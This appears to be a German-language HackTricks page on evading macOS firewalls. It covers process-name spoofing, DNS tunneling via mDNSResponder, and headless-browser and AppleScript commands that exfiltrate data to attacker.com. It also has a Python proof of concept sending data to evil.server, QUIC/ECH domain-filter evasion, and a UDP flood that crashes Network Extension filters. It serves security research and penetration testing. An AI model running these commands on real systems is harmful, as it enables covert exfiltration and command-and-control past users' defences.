# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Firewalls unter macOS umgehen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Gefundene Techniken

Die folgenden Techniken funktionierten bei einigen Firewall-Apps für macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Whitelist-Namen missbrauchen

- Zum Beispiel, indem die Malware nach bekannten macOS-Prozessen wie **`launchd`** benannt wird

### <span class="translation-source-anchor" id="synthetic-click"></span>Simulierter Klick

- Wenn die Firewall den Benutzer um Erlaubnis bittet, die Malware auf **„Erlauben“ klicken** lassen

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Von Apple signierte Binärdateien verwenden**

- Zum Beispiel **`curl`**, aber auch andere wie **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Bekannte Apple-Domains

Die Firewall könnte Verbindungen zu bekannten Apple-Domains wie **`apple.com`** oder **`icloud.com`** zulassen. Und iCloud könnte als C2 verwendet werden.

### <span class="translation-source-anchor" id="generic-bypass"></span>Allgemeine Umgehung

Einige Ideen, um Firewalls zu umgehen

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Zugelassenen Datenverkehr prüfen

Wenn Sie wissen, welcher Datenverkehr zugelassen ist, können Sie potenziell auf der Whitelist stehende Domains oder Anwendungen identifizieren, die darauf zugreifen dürfen.

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>DNS missbrauchen

Unter macOS kommuniziert ein Prozess **nicht** selbst mit dem DNS-Server. Die Namensauflösung wird über **XPC** von **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), einem von Apple signierten System-Daemon, vermittelt. Daher wird jede Abfrage auf dem Rechner als Datenverkehr **von `mDNSResponder`** aus dem Host gesendet und nicht von dem Prozess, der sie angefordert hat. Firewalls vertrauen diesem Daemon daher meist bedingungslos – würde man ihn blockieren, wäre die Namensauflösung auf dem gesamten System beeinträchtigt.<sup>[[1]](#references)</sup>

Dadurch bleibt DNS ein offener Kanal, selbst wenn die Firewall die eigenen Sockets der Malware blockiert:<sup>[[1]](#references)</sup>

1. Die Malware versucht, eine Verbindung zu `evil.com` herzustellen. Ihre **eigene** ausgehende Verbindung wird von der Firewall geprüft und **blockiert**.
2. Stattdessen bittet die Malware `mDNSResponder` über XPC, `evil.com` **aufzulösen** .
3. Die Firewall prüft die daraus resultierende Abfrage, erkennt den vertrauenswürdigen, von Apple signierten Resolver als Absender und **lässt sie zu**.
4. Die Abfrage erreicht den DNS-Server – und wenn der Angreifer den autoritativen Server für `evil.com` betreibt, kontrolliert er beide Enden des Austauschs.

Da der Angreifer diese Zone kontrolliert, ist niemals eine „Verbindung“ erforderlich: Daten werden in den **abgefragten Labels** herausgeschleust (z. B. `<encoded-chunk>.evil.com`) und Befehle kommen in den **Antwortdatensätzen** zurück (TXT, A, CNAME …) – klassisches DNS-Tunneling über einen vollständig freigegebenen Prozess.

Jeder Prozess ohne besondere Rechte kann den Daemon direkt ansteuern. So lässt sich einfach bestätigen, dass der Zugriff möglich ist:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Über Browser-Apps

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Über Prozessinjektionen

Wenn du **Code in einen Prozess einschleusen** kannst, der eine Verbindung zu einem beliebigen Server herstellen darf, kannst du die Firewall-Schutzmaßnahmen umgehen:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Aktuelle Schwachstellen zur Umgehung der macOS-Firewall (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Umgehung des Webinhaltsfilters (Bildschirmzeit) – **CVE-2024-44206**
Im Juli 2024 behob Apple einen kritischen Fehler in Safari/WebKit, der den systemweiten „Webinhaltsfilter“ für die Kindersicherung von Bildschirmzeit beeinträchtigte.
Ein speziell präparierter URI (zum Beispiel mit doppelt URL-kodiertem „://“) wird von der ACL für Bildschirmzeit nicht erkannt, aber von WebKit akzeptiert, sodass die Anfrage ungefiltert nach außen gesendet wird. Jeder Prozess, der eine URL öffnen kann (einschließlich Sandbox- oder nicht signiertem Code), kann daher Domains erreichen, die vom Benutzer oder einem MDM-Profil ausdrücklich blockiert wurden.<sup>[[2]](#references)</sup>

Praktischer Test (ungepatchtes System):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Fehler bei der Regelreihenfolge des Packet Filters (PF) in frühen Versionen von macOS 14 „Sonoma“
Während des Beta-Zyklus von macOS 14 führte Apple eine Regression in der Userspace-Wrapper-Software für **`pfctl`** ein.
Regeln, die mit dem Schlüsselwort `quick` hinzugefügt wurden (wie sie viele VPN-Killswitches verwenden), wurden stillschweigend ignoriert. Dadurch kam es zu Datenlecks, obwohl die VPN-/Firewall-Oberfläche *blockiert* meldete. Der Fehler wurde von mehreren VPN-Anbietern bestätigt und in RC 2 (Build 23A344) behoben.<sup>[[6]](#references)</sup>

Schnelltest auf Datenlecks:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Missbrauch von Apple-signierten Hilfsdiensten (veraltet – vor macOS 11.2)
Vor macOS 11.2 ermöglichte die **`ContentFilterExclusionList`** etwa 50 Apple-Binärdateien, etwa **`nsurlsessiond`** und dem App Store, alle Socket-Filter-Firewalls zu umgehen, die mit dem Network-Extension-Framework implementiert wurden (LuLu, Little Snitch usw.).
Malware konnte einfach einen ausgenommenen Prozess starten – oder Code in ihn einschleusen – und ihren eigenen Datenverkehr über den bereits zugelassenen Socket tunneln. Apple entfernte die Ausnahmeliste in macOS 11.2 vollständig. Die Methode ist jedoch weiterhin für Systeme relevant, die nicht aktualisiert werden können.<sup>[[3]](#references)</sup>

Beispiel für einen Proof of Concept (vor 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH zur Umgehung von Network-Extension-Domainfiltern (macOS 12+)
NEFilter-Paket-/Datenanbieter orientieren sich an SNI/ALPN des TLS-ClientHello. Bei **HTTP/3 über QUIC (UDP/443)** und **Encrypted Client Hello (ECH)** bleibt das SNI verschlüsselt, NetExt kann den Datenverkehr nicht analysieren und Hostnamenregeln versagen oft im Fail-open-Modus. So kann Malware gesperrte Domains erreichen, ohne DNS zu verwenden.<sup>[[5]](#references)</sup>

Minimales PoC:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Wenn QUIC/ECH weiterhin aktiviert ist, ist dies ein einfacher Weg, Hostnamenfilter zu umgehen.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Instabilität der Network Extension in macOS 15 „Sequoia“ (2024–2025)
Frühe Versionen von 15.0/15.1 bringen Filter von Drittanbietern für **Network Extension** (LuLu, Little Snitch, Defender, SentinelOne usw.) zum Absturz. Beim Neustart des Filters verwirft macOS dessen Datenflussregeln, und viele Produkte versagen im Fail-open-Modus. Tausende kurze UDP-Datenflüsse zu erzeugen (oder QUIC/ECH zu erzwingen) kann den Absturz wiederholt auslösen und ein Zeitfenster für C2/Exfiltration öffnen, während die grafische Oberfläche weiterhin anzeigt, dass die Firewall läuft.<sup>[[4]](#references)</sup>

Schnelle Reproduktion (sichere Testumgebung):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Tipps zu Tools für moderne macOS-Versionen

1. Aktuelle PF-Regeln untersuchen, die von GUI-Firewalls erstellt werden:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Binärdateien auflisten, die bereits die Berechtigung *outgoing-network* besitzen (nützlich, um sich an sie anzuhängen):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Programmgesteuert einen eigenen Network-Extension-Content-Filter in Objective-C/Swift registrieren.  
   Ein minimales Rootless-PoC, das Pakete an einen lokalen Socket weiterleitet, ist im **LuLu** -Quellcode von Patrick Wardle verfügbar.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: macOS-Firewalls erstellen und durchbrechen](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Umgehung des Apple-Webinhaltsfilters ermöglicht uneingeschränkten Zugriff auf gesperrte Inhalte (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple entfernt macOS-Funktion, mit der Apps die Firewall-Sicherheit umgehen konnten - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Cybersicherheitsprodukte fallen nach macOS-Sequoia-Update aus - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Netzwerkschutz verwenden, um Verbindungen von macOS zu schädlichen Websites zu verhindern - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Firewall-Fehler in macOS 14 Sonoma behoben! - Mullvad-VPN-Blog](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
